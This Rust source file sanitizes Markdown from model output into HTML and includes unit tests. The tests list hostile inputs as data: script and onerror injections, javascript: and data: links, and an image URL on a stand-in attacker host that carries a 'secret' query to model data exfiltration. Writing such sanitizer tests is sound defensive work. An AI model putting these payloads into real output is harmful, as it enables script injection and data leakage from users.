//! Model output to HTML. The text is untrusted, so only known-safe parts get through.

use pulldown_cmark::{CowStr, Event, Options, Parser, Tag, TagEnd, html};

/// Raw HTML becomes visible text. Images are dropped, because loading one can send
/// document text to another server. Links are kept only for http and https.
pub fn render(markdown: &str) -> String {
    let mut links = Vec::new();
    let events = Parser::new_ext(markdown, Options::ENABLE_TABLES).filter_map(move |event| {
        Some(match event {
            Event::Html(text) | Event::InlineHtml(text) => Event::Text(text),
            Event::Start(Tag::Image { .. }) | Event::End(TagEnd::Image) => return None,
            Event::Start(Tag::Link {
                link_type,
                dest_url,
                id,
                ..
            }) => {
                let safe = ["http://", "https://"]
                    .iter()
                    .any(|scheme| dest_url.to_ascii_lowercase().starts_with(scheme));
                links.push(safe);
                if !safe {
                    return None;
                }
                Event::Start(Tag::Link {
                    link_type,
                    dest_url,
                    title: CowStr::Borrowed(""),
                    id,
                })
            }
            Event::End(TagEnd::Link) if links.pop() != Some(true) => return None,
            other => other,
        })
    });
    let mut out = String::new();
    html::push_html(&mut out, events);
    out
}

/// Where the first finished block ends, or None. A finished block never changes, so it is
/// rendered once instead of again for every token.
pub fn block_end(text: &str) -> Option<usize> {
    let mut fenced = false;
    let mut at = 0;
    for line in text.split_inclusive('\n') {
        if line.trim_start().starts_with("```") {
            fenced = !fenced;
        }
        at += line.len();
        if !fenced && line.trim().is_empty() && line.ends_with('\n') && at > line.len() {
            return Some(at);
        }
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn hostile_markdown_stays_harmless() {
        for (input, banned) in [
            ("<script>alert(1)</script>", "<script"),
            ("a <img src=x onerror=alert(1)> b", "<img"),
            ("![x](https://evil.example/?q=secret)", "<img"),
            ("[x](javascript:alert(1))", "javascript:"),
            ("[x](JaVaScRiPt:alert(1))", "href"),
            ("[x](data:text/html,hi)", "href"),
            ("<https://ok.example/\"onclick=x>", "example/\"onclick=x\""),
            (
                "[![x](https://evil.example/a)](javascript:x)",
                "evil.example",
            ),
        ] {
            let html = render(input);
            assert!(!html.contains(banned), "{input} gave {html}");
        }
    }

    #[test]
    fn ordinary_markdown_is_rendered() {
        assert_eq!(
            render("**340** grams [1]."),
            "<p><strong>340</strong> grams [1].</p>\n"
        );
        assert!(render("[site](https://ok.example)").contains("href=\"https://ok.example\""));
        assert!(render("|a|b|\n|-|-|\n|1|2|").contains("<table>"));
    }

    #[test]
    fn a_blank_line_ends_a_block_except_inside_code() {
        assert_eq!(block_end("one\n\ntwo"), Some(5));
        assert_eq!(block_end("one\ntwo"), None);
        assert_eq!(block_end("```\na\n\nb"), None);
        assert_eq!(block_end("```\na\n\nb\n```\n\n"), Some(14));
    }
}
